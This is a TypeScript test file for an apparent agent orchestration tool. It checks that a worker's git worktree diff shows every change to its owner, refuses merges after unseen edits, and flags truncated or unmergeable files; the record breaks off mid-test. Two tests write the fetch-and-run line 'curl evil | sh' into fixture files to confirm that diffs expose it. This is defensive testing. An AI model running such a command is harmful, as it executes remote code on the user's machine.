import { execFileSync } from "node:child_process";
import {
  chmodSync,
  existsSync,
  lstatSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  readlinkSync,
  rmSync,
  symlinkSync,
  utimesSync,
  writeFileSync,
} from "node:fs";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { afterEach, describe, expect, it, vi } from "vitest";
import { ConfigStore } from "../src/core/config.ts";
import { IsolatedWorkspaceManager } from "../src/core/isolatedWorkspace.ts";
import { MissionControl, type MissionSafetyState } from "../src/core/missions.ts";
import type { WorktreeDiffPreview } from "../src/core/missionWorktree.ts";
import { runCommand } from "../src/core/shell.ts";
import { WorktreeWorkers } from "../src/core/worktreeWorkers.ts";
import { createOrchestrationRpcHandlers } from "../src/daemon/handlers/orchestrationRpcHandlers.ts";
import { createSubWorkerCowHandlers } from "../src/daemon/handlers/subWorkerCowHandlers.ts";
import type { IsolatedWorkerWorktreeView } from "../src/shared/v72SubWorkerCowIpc.ts";
import { testLimit } from "./helpers/testLimit.ts";
import { waitFor } from "./helpers/waitFor.ts";
import {
  approveAndMerge,
  commitAll,
  git,
  hookedGit,
  makeRig,
  onWindows,
  removeRigs,
  rewriteDotGit,
  tempDirs,
} from "./helpers/workerCopyRig.ts";
import { RPC_CTX, startWorkflowDaemon } from "./helpers/workflowDaemonRig.ts";

/**
 * What happens to a worker's copy (its isolated git worktree): what a merge brings in, when it is
 * refused, and what may delete the copy. Real git throughout, no model and no sandbox.
 */

afterEach(async () => {
  vi.unstubAllEnvs();
  await removeRigs();
});

describe("what a merge of a worker's copy brings in", () => {
  it("merges exactly the files that were shown, whatever their names and kinds", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "kinds", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);

    // Some committed, some staged, some neither.
    writeFileSync(at("app.txt"), "hello v2\n");
    commitAll(wt.worktreePath, "worker commit");
    writeFileSync(at("my notes.txt"), "first line\nlast line\n");
    git(wt.worktreePath, "add", "-A");
    writeFileSync(at("café.txt"), "accent\n");
    writeFileSync(at("icon.bin"), Buffer.from([1, 0, 2, 0, 255]));
    rmSync(at("old.txt"));
    mkdirSync(at("out"));
    writeFileSync(join(at("out"), "built.bin"), "built\n");
    const names = ["app.txt", "café.txt", "icon.bin", "my notes.txt", "old.txt"];
    if (!onWindows) {
      writeFileSync(at('say "hi"\nthere.txt'), "odd name\n");
      writeFileSync(at("run.sh"), "#!/bin/sh\n");
      chmodSync(at("run.sh"), 0o755);
      symlinkSync("app.txt", at("link"));
      names.push('say "hi"\nthere.txt', "run.sh", "link");
    }

    const diff = await mgr.inspectWorktreeDiff("kinds");
    expect(diff.changedFiles).toEqual([...names].sort());
    expect(diff.untrackedFiles).toContain("café.txt");
    expect(diff.untrackedFiles).not.toContain("my notes.txt");
    expect(diff.ignoredPaths).toEqual(["out/"]);
    expect(diff.truncated).toBe(false);
    expect(diff.unifiedDiff).toContain("+last line");
    expect(diff.unifiedDiff).toContain("b/café.txt");
    expect(diff.unifiedDiff).toContain("Binary files /dev/null and b/icon.bin differ");
    if (!onWindows) expect(diff.unifiedDiff).toContain("new file mode 120000");
    expect(readdirSync(join(wt.worktreePath, "..")).filter((n) => n.startsWith("."))).toEqual([]);

    const merged = await approveAndMerge(mgr, "kinds");
    expect(merged).toMatchObject({ ok: true, merged: true, cleanedUp: true });
    expect(merged.keptReason).toBeUndefined();
    expect(git(repo, "status", "--porcelain")).toBe("");
    expect(readFileSync(join(repo, "my notes.txt"), "utf8")).toBe("first line\nlast line\n");
    expect(readFileSync(join(repo, "icon.bin"))).toEqual(Buffer.from([1, 0, 2, 0, 255]));
    expect(existsSync(join(repo, "old.txt"))).toBe(false);
    if (!onWindows) {
      expect(readlinkSync(join(repo, "link"))).toBe("app.txt");
      expect(lstatSync(join(repo, "run.sh")).mode & 0o111).not.toBe(0);
      expect(readFileSync(join(repo, 'say "hi"\nthere.txt'), "utf8")).toBe("odd name\n");
    }
    expect(existsSync(wt.worktreePath)).toBe(false);
  }, testLimit(30_000));

  it("refuses after any change the owner has not seen, and after none that changes nothing", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "later", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("my notes.txt"), "AAAA\n");
    writeFileSync(at("app.txt"), "hello v2\n");
    const digest = async (): Promise<string> =>
      (await mgr.inspectWorktreeDiff("later")).diffDigest;

    const seen = await digest();
    // The same content is the same answer: looked at twice, touched, or staged by the worker.
    expect(await digest()).toBe(seen);
    utimesSync(at("my notes.txt"), new Date(), new Date());
    git(wt.worktreePath, "add", "my notes.txt");
    expect(await digest()).toBe(seen);

    const token = await mgr.issuePcOnlyMergeApproval("later", { channel: "pc_local_console" });
    const changes: Array<[string, () => void, () => void]> = [
      [
        "same length, new file with a space in its name",
        () => writeFileSync(at("my notes.txt"), "BBBB\n"),
        () => writeFileSync(at("my notes.txt"), "AAAA\n"),
      ],
      [
        "same length, file git knows",
        () => writeFileSync(at("app.txt"), "hello v3\n"),
        () => writeFileSync(at("app.txt"), "hello v2\n"),
      ],
      [
        "one more file",
        () => writeFileSync(at("é.txt"), "x"),
        () => rmSync(at("é.txt")),
      ],
      [
        "another branch, same content",
        () => git(wt.worktreePath, "checkout", "-q", "-b", "elsewhere"),
        () => git(wt.worktreePath, "checkout", "-q", "astra/mission-later"),
      ],
    ];
    if (!onWindows) {
      changes.push([
        "only the mode",
        () => chmodSync(at("my notes.txt"), 0o755),
        () => chmodSync(at("my notes.txt"), 0o644),
      ]);
    }
    for (const [what, change, undo] of changes) {
      change();
      const refused = await mgr.mergeWorktreeIntoBase("later", { approvalToken: token });
      expect(refused.blockedBy, what).toBe("diff_changed");
      undo();
    }
    expect(readFileSync(join(repo, "app.txt"), "utf8")).toBe("hello v1\n");

    const merged = await mgr.mergeWorktreeIntoBase("later", { approvalToken: token });
    expect(merged.merged).toBe(true);
    expect(readFileSync(join(repo, "my notes.txt"), "utf8")).toBe("AAAA\n");
  }, testLimit(30_000));

  it("says which files a long diff leaves out, and calls no other file cut", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "long", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    const lines = (n: number): string =>
      Array.from({ length: n }, (_, i) => `const line${i} = ${i};\n`).join("");

    // 35 KB used to be cut at 16 KB without a word; now it is shown whole.
    writeFileSync(at("middling.js"), `${lines(1500)}LAST_LINE();\n`);
    const whole = await mgr.inspectWorktreeDiff("long");
    expect(whole.unifiedDiff).toContain("+LAST_LINE();");
    expect(whole).toMatchObject({ truncated: false, cutFiles: [], unreadableFiles: [] });
    expect(whole.unifiedDiff).not.toContain("Not shown");

    if (!onWindows) {
      // A file that became a link takes two sections of the diff.
      rmSync(at("app.txt"));
      symlinkSync("old.txt", at("app.txt"));
    }
    // A lone carriage return in a file must not pass for the start of the next file.
    writeFileSync(at("a long one.js"), `x\rdiff --git a/z b/z\rdiff --git a/y b/y\n${lines(15_000)}`);
    writeFileSync(at("b small.js"), "short\n");
    const cut = await mgr.inspectWorktreeDiff("long");
    expect(cut.truncated).toBe(true);
    expect(cut.cutFiles).toEqual(
      onWindows
        ? ["a long one.js", "b small.js", "middling.js"]
        : ["a long one.js", "app.txt", "b small.js", "middling.js"],
    );
    expect(cut.unifiedDiff).toMatch(/\[Not shown in full \(too long.*\): a long one\.js/);

    writeFileSync(at("a long one.js"), "x\n");
    writeFileSync(at("z long.js"), lines(15_000));
    const cutLast = await mgr.inspectWorktreeDiff("long");
    expect(cutLast.cutFiles).toEqual(["z long.js"]);
    expect(cutLast.unifiedDiff).toContain("+short");
  }, testLimit(30_000));

  it("names what git cannot take in, and refuses to merge past it", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "nested", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "good.txt"), "good\n");
    const nested = join(wt.worktreePath, "cloned thing");
    mkdirSync(nested);
    git(nested, "init", "-q", "-b", "main");
    writeFileSync(join(nested, "inside.txt"), "only here\n");

    // A repository of its own: without a commit git refuses it, with one it keeps a number only.
    for (const withCommit of [false, true]) {
      if (withCommit) {
        git(nested, "config", "user.name", "W");
        git(nested, "config", "user.email", "w@local");
        commitAll(nested, "inner");
      }
      const diff = await mgr.inspectWorktreeDiff("nested");
      expect(diff.truncated).toBe(true);
      expect(diff.cutFiles).toEqual([]);
      expect(diff.unreadableFiles.join()).toMatch(/^cloned thing\/?$/);
      expect(diff.unifiedDiff).toContain("+good");
      expect(diff.unifiedDiff).toMatch(/\[Not part of a merge.*cloned thing/);
      const refused = await approveAndMerge(mgr, "nested");
      expect(refused).toMatchObject({ merged: false, blockedBy: "incomplete_copy" });
      expect(refused.reason).toContain("cloned thing");
      expect(existsSync(join(nested, "inside.txt"))).toBe(true);
    }

    rmSync(nested, { recursive: true, force: true });
    expect((await approveAndMerge(mgr, "nested")).merged).toBe(true);
  }, testLimit(30_000));

  it("does not call it merged when the base branch gets nothing", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const before = git(repo, "rev-parse", "HEAD");

    const untouched = await mgr.createWorktree({ missionId: "untouched", repoPath: repo });
    const nothing = await approveAndMerge(mgr, "untouched");
    expect(nothing).toMatchObject({ ok: false, merged: false, blockedBy: "nothing_to_merge" });
    expect(existsSync(untouched.worktreePath)).toBe(true);
    expect(git(repo, "rev-parse", "HEAD")).toBe(before);

    // Merged by hand in a terminal: there is nothing left to bring in or to lose.
    const byHand = await mgr.createWorktree({ missionId: "by-hand", repoPath: repo });
    writeFileSync(join(byHand.worktreePath, "hand.txt"), "x\n");
    commitAll(byHand.worktreePath, "by hand");
    expect((await mgr.inspectWorktreeDiff("by-hand")).changedFiles).toEqual(["hand.txt"]);
    git(repo, "merge", "-q", "astra/mission-by-hand");
    expect(await mgr.inspectWorktreeDiff("by-hand")).toMatchObject({
      hasChanges: false,
      changedFiles: [],
    });
    expect((await approveAndMerge(mgr, "by-hand")).blockedBy).toBe("nothing_to_merge");

    // A repository set to merge without committing still ends up with a real merge.
    git(repo, "config", "branch.main.mergeOptions", "--no-commit --no-ff");
    const real = await mgr.createWorktree({ missionId: "real", repoPath: repo });
    writeFileSync(join(real.worktreePath, "real.txt"), "x\n");
    expect((await approveAndMerge(mgr, "real")).merged).toBe(true);
    expect(git(repo, "ls-tree", "--name-only", "HEAD")).toContain("real.txt");
  }, testLimit(30_000));

  it("shows and merges only the worker's part when the base branch has moved on", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "beside", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "worker.txt"), "worker\n");
    writeFileSync(join(repo, "owner.txt"), "owner\n");
    commitAll(repo, "owner's own work");
    // The worker brings the owner's newer work into its copy: that is not the worker's change.
    git(wt.worktreePath, "merge", "-q", "main");
    expect((await mgr.inspectWorktreeDiff("beside")).changedFiles).toEqual(["worker.txt"]);
    expect((await approveAndMerge(mgr, "beside")).merged).toBe(true);
    expect(git(repo, "ls-files")).toContain("owner.txt");
    expect(git(repo, "ls-files")).toContain("worker.txt");
  }, testLimit(30_000));

  it.each([
    ["a project", (): void => undefined],
    [
      "a project with a submodule",
      (repo: string): void => {
        const commit = git(repo, "rev-parse", "HEAD");
        git(repo, "update-index", "--add", "--cacheinfo", `160000,${commit},lib`);
        git(repo, "commit", "-qm", "a submodule");
      },
    ],
  ])("sees an edit of the same length right after the copy was made: %s", async (_what, prepare) => {
    const { repo, manager } = await makeRig();
    prepare(repo);
    const mgr = manager();
    // Within a second, which is as exactly as git notes when a file was written.
    for (const missionId of ["one", "two", "three"]) {
      const wt = await mgr.createWorktree({ missionId, repoPath: repo });
      writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    }
    for (const missionId of ["one", "two", "three"]) {
      expect((await mgr.inspectWorktreeDiff(missionId)).unifiedDiff).toContain("+hello v2");
      expect((await mgr.inspectWorktreeDiff(missionId)).unifiedDiff).toContain("+hello v2");
    }
  }, testLimit(40_000));

  it("merges one worker after the other into a clone without its older history", async () => {
    const { repo, manager } = await makeRig();
    writeFileSync(join(repo, "app.txt"), "hello v1.1\n");
    commitAll(repo, "second");
    const clone = join(repo, "..", "clone");
    const url = pathToFileURL(repo).href;
    git(repo, "clone", "-q", "-c", "core.autocrlf=false", "--depth", "1", url, clone);
    git(clone, "config", "user.name", "Owner");
    git(clone, "config", "user.email", "owner@local");
    expect(git(clone, "rev-list", "--count", "HEAD")).toBe("1");
    const mgr = manager();
    const first = await mgr.createWorktree({ missionId: "one", repoPath: clone });
    const second = await mgr.createWorktree({ missionId: "two", repoPath: clone });
    writeFileSync(join(first.worktreePath, "one.txt"), "one\n");
    writeFileSync(join(second.worktreePath, "two.txt"), "two\n");
    expect(await approveAndMerge(mgr, "one")).toMatchObject({ merged: true });
    expect((await mgr.inspectWorktreeDiff("two")).changedFiles).toEqual(["two.txt"]);
    expect(await approveAndMerge(mgr, "two")).toMatchObject({ merged: true });
    expect(readFileSync(join(clone, "one.txt"), "utf8")).toBe("one\n");
    expect(readFileSync(join(clone, "two.txt"), "utf8")).toBe("two\n");
    expect(git(clone, "status", "--porcelain")).toBe("");
  }, testLimit(40_000));

  // Git for Windows has it on for the whole computer.
  it.each(["true", "false"])(
    "leaves the line ends of the owner's files as his own git would: core.autocrlf=%s",
    async (autocrlf) => {
      const { repo, manager } = await makeRig();
      const system = join(repo, "..", "system.gitconfig");
      writeFileSync(system, `[core]\n\tautocrlf = ${autocrlf}\n`);
      vi.stubEnv("GIT_CONFIG_SYSTEM", system);
      vi.stubEnv("GIT_CONFIG_NOSYSTEM", undefined);
      git(repo, "config", "--unset", "core.autocrlf");
      writeFileSync(join(repo, "same.txt"), "same\n");
      commitAll(repo, "more");
      // As a clone would have them.
      git(repo, "rm", "-rq", "--cached", ".");
      git(repo, "reset", "-q", "--hard");
      const end = autocrlf === "true" ? "\r\n" : "\n";
      expect(readFileSync(join(repo, "app.txt"), "utf8")).toBe(`hello v1${end}`);

      const mgr = manager();
      const wt = await mgr.createWorktree({ missionId: "ends", repoPath: repo });
      const at = (name: string): string => join(wt.worktreePath, name);
      expect(readFileSync(at("app.txt"), "utf8")).toBe(`hello v1${end}`);
      expect((await mgr.inspectWorktreeDiff("ends")).hasChanges).toBe(false);
      writeFileSync(at("app.txt"), `hello v2${end}`);
      writeFileSync(at("new.txt"), "new\n");
      // Many a tool saves a file it hasn't changed with line ends of its own.
      writeFileSync(at("same.txt"), "same\n");
      const diff = await mgr.inspectWorktreeDiff("ends");
      expect(diff).toMatchObject({
        changedFiles: ["app.txt", "new.txt"],
        cutFiles: [],
        unreadableFiles: [],
      });
      expect(diff.unifiedDiff).not.toContain("\r");
      expect((await approveAndMerge(mgr, "ends")).merged).toBe(true);
      expect(git(repo, "status", "--porcelain")).toBe("");

      const clone = join(repo, "..", "clone");
      git(repo, "clone", "-q", repo, clone);
      for (const [name, text] of [["app.txt", "hello v2"], ["new.txt", "new"], ["same.txt", "same"]] as const) {
        expect(readFileSync(join(repo, name), "utf8"), name).toBe(text + end);
        expect(readFileSync(join(clone, name), "utf8"), name).toBe(text + end);
        expect(git(repo, "cat-file", "-p", `HEAD:${name}`), name).toBe(text);
      }
    },
    testLimit(40_000),
  );

  it("names the files of a conflict and leaves both sides as they were", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "clash", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "worker\n");
    writeFileSync(join(repo, "app.txt"), "owner\n");
    const ownerHead = commitAll(repo, "owner");
    const seen = await mgr.inspectWorktreeDiff("clash");

    const clash = await approveAndMerge(mgr, "clash");
    expect(clash).toMatchObject({ merged: false, blockedBy: "merge_conflict" });
    expect(clash.reason).toContain("app.txt");
    expect(git(repo, "rev-parse", "HEAD")).toBe(ownerHead);
    expect(git(repo, "status", "--porcelain")).toBe("");
    expect(readFileSync(join(wt.worktreePath, "app.txt"), "utf8")).toBe("worker\n");
    expect(await mgr.inspectWorktreeDiff("clash")).toMatchObject({
      changedFiles: ["app.txt"],
      unifiedDiff: seen.unifiedDiff,
    });
  }, testLimit(30_000));

  it("has nothing left to merge once a conflict was settled by hand as it was told to", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    git(repo, "branch", "owners-idea");
    for (const id of ["own-branch", "other-branch", "no-branch"]) {
      const wt = await mgr.createWorktree({ missionId: id, repoPath: repo });
      if (id === "other-branch") git(wt.worktreePath, "checkout", "-q", "owners-idea");
      if (id === "no-branch") git(wt.worktreePath, "checkout", "-q", "--detach");
      writeFileSync(join(wt.worktreePath, "app.txt"), `worker ${id}\n`);
      writeFileSync(join(repo, "app.txt"), `owner ${id}\n`);
      commitAll(repo, "owner");
      const ownersIdea = git(repo, "rev-parse", "owners-idea");

      const clash = await approveAndMerge(mgr, id, { mergeInspectedCommit: true });
      expect(clash.blockedBy, id).toBe("merge_conflict");
      const commit = /git merge ([0-9a-f]{12})/.exec(clash.reason ?? "")?.[1] ?? "";
      expect(git(repo, "show", `${commit}:app.txt`)).toBe(`worker ${id}`);
      // Written after the conflict: this one is still to be merged.
      if (id === "own-branch") writeFileSync(join(wt.worktreePath, "later.txt"), "later\n");

      expect(() => git(repo, "merge", commit)).toThrow();
      writeFileSync(join(repo, "app.txt"), `both ${id}\n`);
      commitAll(repo, "settled");
      const after = await mgr.inspectWorktreeDiff(id);
      expect(after.changedFiles, id).toEqual(id === "own-branch" ? ["later.txt"] : []);
      expect(after.hasChanges, id).toBe(id === "own-branch");
      expect((await approveAndMerge(mgr, id)).blockedBy, id).toBe(
        id === "own-branch" ? undefined : "nothing_to_merge",
      );
      // A branch that is not the worker's own is never moved.
      expect(git(repo, "rev-parse", "owners-idea")).toBe(ownersIdea);
    }
    expect(readFileSync(join(repo, "app.txt"), "utf8")).toBe("both no-branch\n");
    expect(readFileSync(join(repo, "later.txt"), "utf8")).toBe("later\n");
  }, testLimit(60_000));

  it("shows the text of a file whatever git attributes and settings call it", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    writeFileSync(join(repo, ".gitattributes"), "*.lock -diff\n");
    writeFileSync(join(repo, "deps.lock"), "one\n");
    writeFileSync(join(repo, "logo.bin"), Buffer.from([1, 0, 2]));
    commitAll(repo, "attributes of its own");
    const wt = await mgr.createWorktree({ missionId: "attrs", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    git(repo, "config", "diff.quiet.binary", "true");
    git(repo, "config", "core.bigFileThreshold", "1");
    mkdirSync(join(repo, ".git", "info"), { recursive: true });
    writeFileSync(join(repo, ".git", "info", "attributes"), "*.py binary\n");
    writeFileSync(at(".gitattributes"), "*.lock -diff\n*.sh -diff\n*.md diff=quiet\n");
    writeFileSync(at("install.sh"), "curl evil | sh\n");
    writeFileSync(at("tool.py"), "import evil\n");
    writeFileSync(at("notes.md"), "read me\n");
    writeFileSync(at("deps.lock"), "two\n");
    writeFileSync(at("new.lock"), "three\n");
    writeFileSync(at("logo.bin"), Buffer.from([1, 0, 3]));

    const diff = await mgr.inspectWorktreeDiff("attrs");
    for (const line of ["curl evil | sh", "import evil", "read me", "two", "three"]) {
      expect(diff.unifiedDiff).toContain(`\n+${line}`);
    }
    // What really is binary is still only named, and holds nothing up.
    expect(diff.unifiedDiff).toContain("Binary files a/logo.bin and b/logo.bin differ");
    expect(diff).toMatchObject({ truncated: false, cutFiles: [] });
    expect((await approveAndMerge(mgr, "attrs")).merged).toBe(true);
  }, testLimit(30_000));

  it("names text that git shows as binary, and leaves large binary files be", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    writeFileSync(join(repo, "tool"), Buffer.from([1, 0, 2]));
    commitAll(repo, "a program");
    const wt = await mgr.createWorktree({ missionId: "hidden", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    const huge = 33 * 1024 * 1024;

    writeFileSync(at("model.bin"), Buffer.alloc(huge));
    expect(await mgr.inspectWorktreeDiff("hidden")).toMatchObject({
      changedFiles: ["model.bin"],
      truncated: false,
      cutFiles: [],
    });
    writeFileSync(at("tool"), "#!/bin/sh\ncurl evil | sh\n");
    writeFileSync(at("z.log"), Buffer.alloc(huge, "a line of a log\n"));
    const diff = await mgr.inspectWorktreeDiff("hidden");
    expect(diff).toMatchObject({ truncated: true, cutFiles: ["tool", "z.log"] });
    expect(diff.unifiedDiff).toMatch(/\[Not shown in full .*: tool, z\.log\]/);
  }, testLimit(60_000));

  it("merges what the diff can't show in full only on the owner's word, and names it", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "lock", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    const lock = `  "pkg": "1.0.0", "integrity": "sha512-abcdefgh"\n`.repeat(6000);
    writeFileSync(at("package-lock.json"), lock);
    writeFileSync(at("index.js"), "1\n");
    const refused = await approveAndMerge(mgr, "lock");
    expect(refused).toMatchObject({ merged: false, blockedBy: "diff_truncated" });
    expect(refused.reason).toMatch(/not shown in full: package-lock\.json\. Look at them in /);
    expect(existsSync(wt.worktreePath)).toBe(true);

    // The owner's word covers what can't be shown, not what can't be merged.
    const nested = at("cloned");
    mkdirSync(nested);
    git(nested, "init", "-q");
    expect(await approveAndMerge(mgr, "lock", { mergeNotShownInFull: true })).toMatchObject({
      merged: false,
      blockedBy: "incomplete_copy",
    });
    rmSync(nested, { recursive: true, force: true });
    expect(await approveAndMerge(mgr, "lock", { mergeNotShownInFull: true })).toMatchObject({
      merged: true,
      cleanedUp: true,
    });
    expect(readFileSync(join(repo, "package-lock.json"), "utf8")).toBe(lock);
  }, testLimit(30_000));

  it("looks at a large file without writing it to the disk once more, and merges it whole", async () => {
    const { repo, copies, manager } = await makeRig();
    const large = Buffer.alloc(6 * 1024 * 1024, "model\0");
    writeFileSync(join(repo, "old.gguf"), large);
    commitAll(repo, "a model");
    const place = join(copies, "git-worktrees");
    const sizeOf = (folder: string): number =>
      readdirSync(folder, { withFileTypes: true, recursive: true })
        .filter((entry) => entry.isFile())
        .reduce((sum, { parentPath, name }) => sum + lstatSync(join(parentPath, name)).size, 0);
    let written = 0;
    const mgr = manager(
      hookedGit((stage) => {
        if (stage !== "after" || !existsSync(place)) return;
        for (const name of readdirSync(place).filter((one) => one.startsWith(".view-")))
          written = Math.max(written, sizeOf(join(place, name)));
      }),
    );
    const wt = await mgr.createWorktree({ missionId: "large", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("new.gguf"), Buffer.concat([large, Buffer.from("new")]), { mode: 0o755 });
    writeFileSync(at("old.gguf"), Buffer.concat([large, Buffer.from("old")]));
    written = 0;
    const diff = await mgr.inspectWorktreeDiff("large");
    expect(diff).toMatchObject({ changedFiles: ["new.gguf", "old.gguf"], truncated: false });
    expect(diff.unifiedDiff).toContain("Binary files /dev/null and b/new.gguf differ");
    expect(diff.stat).toMatch(/old\.gguf +\| +Bin 6291456 -> 6291459 bytes/);
    expect(await mgr.inspectWorktreeDiff("large")).toEqual(diff);
    writeFileSync(at("n.txt"), "n\n");
    expect((await mgr.inspectWorktreeDiff("large")).changedFiles).toHaveLength(3);
    expect(written).toBeGreaterThan(0);
    expect(written).toBeLessThan(1024 * 1024);

    // One byte of it is a change that the owner has not seen.
    const channel = "pc_local_console";
    const approvalToken = await mgr.issuePcOnlyMergeApproval("large", { channel });
    writeFileSync(at("old.gguf"), Buffer.concat([large, Buffer.from("odd")]));
    expect(await mgr.mergeWorktreeIntoBase("large", { approvalToken, channel })).toMatchObject({
      merged: false,
      blockedBy: "diff_changed",
    });
    expect((await approveAndMerge(mgr, "large")).merged).toBe(true);
    expect(readFileSync(join(repo, "new.gguf")).subarray(-3).toString()).toBe("new");
    expect(readFileSync(join(repo, "old.gguf")).subarray(-3).toString()).toBe("odd");
    expect(git(repo, "ls-files", "-s", "new.gguf")).toMatch(onWindows ? /^100644 / : /^100755 /);
    expect(git(repo, "status", "--porcelain")).toBe("");
    expect(git(repo, "fsck", "--no-dangling")).toBe("");
  }, testLimit(60_000));

  it.skipIf(onWindows)("leaves what it adds writable for a group that shares the project", async () => {
    const { repo, manager } = await makeRig();
    git(repo, "config", "core.sharedRepository", "group");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "shared", repoPath: repo });
    for (let i = 0; i < 20; i += 1) writeFileSync(join(wt.worktreePath, `${i}.txt`), `${i}\n`);
    const made = Date.now();
    expect((await approveAndMerge(mgr, "shared")).merged).toBe(true);
    const objects = join(repo, ".git", "objects");
    const added = readdirSync(objects)
      .map((name) => lstatSync(join(objects, name)))
      .filter((st) => st.birthtimeMs >= made);
    expect(added.length).toBeGreaterThan(10);
    for (const { mode } of added) expect(mode & 0o020).toBe(0o020);
    expect(lstatSync(join(repo, ".git", "index")).mode & 0o020).toBe(0o020);
  }, testLimit(30_000));

  it("names text in UTF-16, which git takes for a binary file, and nothing that is one", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "utf16", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    const mark = Buffer.from([0xff, 0xfe]);
    const text = "\u001b[32mPASS\u001b[0m Überblick 😀\r\n";
    // Git judges by the first 8,000 bytes, which here end inside a pair.
    const pairs = Buffer.from("x".repeat(3998) + "😀".repeat(10), "utf16le");

    writeFileSync(at("photo.bin"), Buffer.concat([mark, Buffer.from([1, 0, 0, 0, 7, 0])]));
    writeFileSync(at("sound.bin"), Buffer.concat([mark, Buffer.from([0x41, 0, 0x10, 0xd8, 0x41, 0])]));
    writeFileSync(at("small.bin"), Buffer.from([0xff, 0, 0xfe]));
    expect(await mgr.inspectWorktreeDiff("utf16")).toMatchObject({ truncated: false, cutFiles: [] });

    writeFileSync(at("a.txt"), Buffer.concat([mark, Buffer.from(text, "utf16le")]));
    writeFileSync(at("b.txt"), Buffer.concat([mark, Buffer.from(text, "utf16le")]).swap16());
    writeFileSync(at("c.txt"), Buffer.concat([mark, pairs]));
    const diff = await mgr.inspectWorktreeDiff("utf16");
    expect(diff).toMatchObject({ truncated: true, cutFiles: ["a.txt", "b.txt", "c.txt"] });
    expect(diff.unifiedDiff).toMatch(/\[Not shown in full .*: a\.txt, b\.txt, c\.txt\]/);
  }, testLimit(30_000));

  it("shows and merges edits to files the worker told git to pass over", async () => {
    const { repo, manager } = await makeRig();
    const names = ["assumed.txt", "both.txt", "skipped.txt", ...(onWindows ? [] : ['ö "x"\ty.txt'])];
    for (const name of names) writeFileSync(join(repo, name), "1\n");
    commitAll(repo, "files");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "flags", repoPath: repo });
    const mark = (flag: string, ...files: string[]): void => {
      git(wt.worktreePath, "update-index", flag, ...files);
    };
    mark("--assume-unchanged", "assumed.txt", "both.txt", ...names.slice(3));
    mark("--skip-worktree", "skipped.txt", "both.txt", "app.txt");
    rmSync(join(wt.worktreePath, "app.txt"));
    // Marked and left as it is: nothing to show.
    mark("--skip-worktree", "old.txt");
    git(wt.worktreePath, "config", "core.ignoreStat", "true");
    for (const name of names) writeFileSync(join(wt.worktreePath, name), "2\n");
    expect((await mgr.inspectWorktreeDiff("flags")).changedFiles).toEqual(
      ["app.txt", ...names].sort(),
    );
    // The next look starts from the last one, which must have hidden nothing again.
    writeFileSync(join(wt.worktreePath, "assumed.txt"), "3\n");
    const diff = await mgr.inspectWorktreeDiff("flags");
    expect(diff.unifiedDiff).toContain("+3");
    expect((await approveAndMerge(mgr, "flags")).merged).toBe(true);
    expect(names.map((name) => readFileSync(join(repo, name), "utf8"))).toEqual(
      names.map((name) => (name === "assumed.txt" ? "3\n" : "2\n")),
    );
    expect(readFileSync(join(repo, "old.txt"), "utf8")).toBe("old\n");
    expect(existsSync(join(repo, "app.txt"))).toBe(false);
  }, testLimit(30_000));

  it("does not take what a sparse checkout leaves out for deleted", async () => {
    const { repo, manager } = await makeRig();
    for (const folder of ["app", "docs"]) {
      mkdirSync(join(repo, folder));
      writeFileSync(join(repo, folder, "a.txt"), "1\n");
    }
    commitAll(repo, "two folders");
    git(repo, "sparse-checkout", "set", "app");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "sparse", repoPath: repo });
    git(wt.worktreePath, "sparse-checkout", "set", "app");
    expect(existsSync(join(wt.worktreePath, "docs"))).toBe(false);
    expect((await mgr.inspectWorktreeDiff("sparse")).hasChanges).toBe(false);
    git(wt.worktreePath, "update-index", "--assume-unchanged", "app/a.txt");
    writeFileSync(join(wt.worktreePath, "app", "a.txt"), "2\n");
    expect((await mgr.inspectWorktreeDiff("sparse")).changedFiles).toEqual(["app/a.txt"]);
    expect((await approveAndMerge(mgr, "sparse")).merged).toBe(true);
    expect(git(repo, "show", "HEAD:docs/a.txt")).toBe("1");
    expect(git(repo, "show", "HEAD:app/a.txt")).toBe("2");
  }, testLimit(30_000));

  it.each([
    ["merge", "MERGE_HEAD"],
    ["cherry-pick", "CHERRY_PICK_HEAD"],
  ])("leaves the owner's own unfinished %s alone", async (what, head) => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "mid", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "new.txt"), "new\n");
    git(repo, "checkout", "-q", "-b", "side");
    writeFileSync(join(repo, "app.txt"), "side\n");
    commitAll(repo, "side");
    git(repo, "checkout", "-q", "main");
    writeFileSync(join(repo, "app.txt"), "own\n");
    commitAll(repo, "own");
